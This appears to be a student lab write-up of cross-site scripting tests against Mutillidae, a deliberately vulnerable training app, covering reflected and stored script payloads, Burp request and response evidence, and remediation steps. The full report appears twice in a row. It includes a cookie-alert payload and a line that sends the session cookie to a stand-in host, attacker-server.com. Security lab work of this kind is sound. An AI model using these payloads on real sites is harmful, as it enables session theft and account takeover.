
# Web Testing 2 — Cross-Site Scripting on Mutillidae

## Vulnerability Details
| Field | Details |
|-------|---------|
| CWE | CWE-79 (XSS) |
| CVSS Score | 6.1 (Medium) |
| URL | http://192.168.137.132/mutillidae |
| Tool | Burp Suite |

## Two Types Tested

### Reflected XSS
**Location:** DNS Lookup page  
**Parameter:** target_host (GET)

```
Payload: <script>alert('XSS')</script>
Result: Alert popup executed — JavaScript runs in browser context
```

Burp Request:
```
GET /mutillidae/index.php?page=dns-lookup.php&target_host=<script>alert('XSS')</script>
```

Burp Response confirmed unencoded output in HTML:
```html
<p>Results for <script>alert('XSS')</script></p>
```

### Stored XSS
**Location:** Add to Blog page  
**Persistence:** Payload stored in database, executes for every visitor

```
Payload: <script>alert('Stored XSS')</script>
Result: Alert fires on every page load — persistent execution
```

### Cookie Exposure Demo
```javascript
<script>alert('Cookie: ' + document.cookie)</script>
```
Session cookie value displayed — demonstrates session hijacking potential.

## Real-World Impact
An attacker could replace the alert() payload with:
```javascript
document.location='http://attacker-server.com/steal?c='+document.cookie
```
This would silently exfiltrate the victim's session cookie enabling complete account takeover.

## Remediation
- Encode all user-supplied output (htmlspecialchars() in PHP)
- Implement Content Security Policy (CSP) headers
- Set HTTPOnly and Secure flags on all session cookies
- Validate and sanitise all input on both client and server side
-# Web Testing 2 — Cross-Site Scripting on Mutillidae

## Vulnerability Details
| Field | Details |
|-------|---------|
| CWE | CWE-79 (XSS) |
| CVSS Score | 6.1 (Medium) |
| URL | http://192.168.137.132/mutillidae |
| Tool | Burp Suite |

## Two Types Tested

### Reflected XSS
**Location:** DNS Lookup page  
**Parameter:** target_host (GET)

```
Payload: <script>alert('XSS')</script>
Result: Alert popup executed — JavaScript runs in browser context
```

Burp Request:
```
GET /mutillidae/index.php?page=dns-lookup.php&target_host=<script>alert('XSS')</script>
```

Burp Response confirmed unencoded output in HTML:
```html
<p>Results for <script>alert('XSS')</script></p>
```

### Stored XSS
**Location:** Add to Blog page  
**Persistence:** Payload stored in database, executes for every visitor

```
Payload: <script>alert('Stored XSS')</script>
Result: Alert fires on every page load — persistent execution
```

### Cookie Exposure Demo
```javascript
<script>alert('Cookie: ' + document.cookie)</script>
```
Session cookie value displayed — demonstrates session hijacking potential.

## Real-World Impact
An attacker could replace the alert() payload with:
```javascript
document.location='http://attacker-server.com/steal?c='+document.cookie
```
This would silently exfiltrate the victim's session cookie enabling complete account takeover.

## Remediation
- Encode all user-supplied output (htmlspecialchars() in PHP)
- Implement Content Security Policy (CSP) headers
- Set HTTPOnly and Secure flags on all session cookies
- Validate and sanitise all input on both client and server side
-
